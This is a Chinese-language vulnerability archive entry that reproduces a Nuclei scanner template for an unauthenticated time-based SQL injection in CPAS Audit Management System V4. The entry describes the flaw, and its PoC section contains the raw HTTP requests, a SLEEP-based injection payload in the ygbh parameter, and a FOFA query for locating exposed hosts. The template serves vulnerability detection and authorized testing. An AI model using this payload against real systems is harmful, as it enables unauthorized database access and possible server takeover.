---
title: 'cpas-managment-sqli: CPAS Management System - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CPAS Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cpas-managment-sqli.yaml
biupoc_url: https://poc.biu.life/ti/XlLVmtTUETUwVd0SbTYCjr7wwqivATcUp5HYhasQnjXGLbcCtgqJwnM5U3nO7wibbUcIsnBp9QKJMVpoOjc4didnLvx9mPGc-IMFSw3G
references:
- https://s4e.io/tools/cpas-management-system-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
---

# cpas-managment-sqli: CPAS Management System - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XlLVmtTUETUwVd0SbTYCjr7wwqivATcUp5HYhasQnjXGLbcCtgqJwnM5U3nO7wibbUcIsnBp9QKJMVpoOjc4didnLvx9mPGc-IMFSw3G) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CPAS Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The CPAS Audit Management System V4 has been identified with an SQL injection vulnerability in the getCurserIfAllowLogin endpoint. This flaw allows unauthenticated remote attackers to exploit the system by injecting malicious SQL queries. Through this vulnerability, attackers can retrieve sensitive data from the database and, under high-privilege circumstances, upload malicious payloads such as web shells to the server. This could potentially lead to a full compromise of the server's system. The vulnerability is triggered via a crafted HTTP POST request containing a malicious ygbh parameter, making it a critical issue that requires immediate remediation to protect the integrity of the system.

## PoC

```yaml
id: cpas-managment-sqli

info:
  name: CPAS Management System - SQL Injection
  author: s4e-io
  severity: high
  description: |
    The CPAS Audit Management System V4 has been identified with an SQL injection vulnerability in the getCurserIfAllowLogin endpoint. This flaw allows unauthenticated remote attackers to exploit the system by injecting malicious SQL queries. Through this vulnerability, attackers can retrieve sensitive data from the database and, under high-privilege circumstances, upload malicious payloads such as web shells to the server. This could potentially lead to a full compromise of the server's system. The vulnerability is triggered via a crafted HTTP POST request containing a malicious ygbh parameter, making it a critical issue that requires immediate remediation to protect the integrity of the system.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FgetCurserIfAllowLogin%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="-58141038"
  tags: cpas,cms,sqli,time-based-sqli,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /cpasm4/login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "/cpasm4/mobileQRCodeController/")'
        internal: true

  - raw:
      - |
        @timeout: 20s
        POST /cpasm4/cpasList/getCurserIfAllowLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        ygbh=q' AND (SELECT 1635 FROM (SELECT(SLEEP(7)))mlQT) AND 'qoYJ'='qoYJ

    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'contains(content_type, "text/plain")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502203d8257c762059fabaadee271373c8c94900f4d6b596ba0d829ae190d3e52e2df022100e6e57e0d304ef39783b24e27833b49b9fd5adb1e2389be426feb7af83068ec81:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cpas-managment-sqli-cpas-management-system-sql-injection.yaml`](../../pocs/2025/2025_cpas-managment-sqli-cpas-management-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cpas-managment-sqli.yaml
- https://s4e.io/tools/cpas-management-system-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
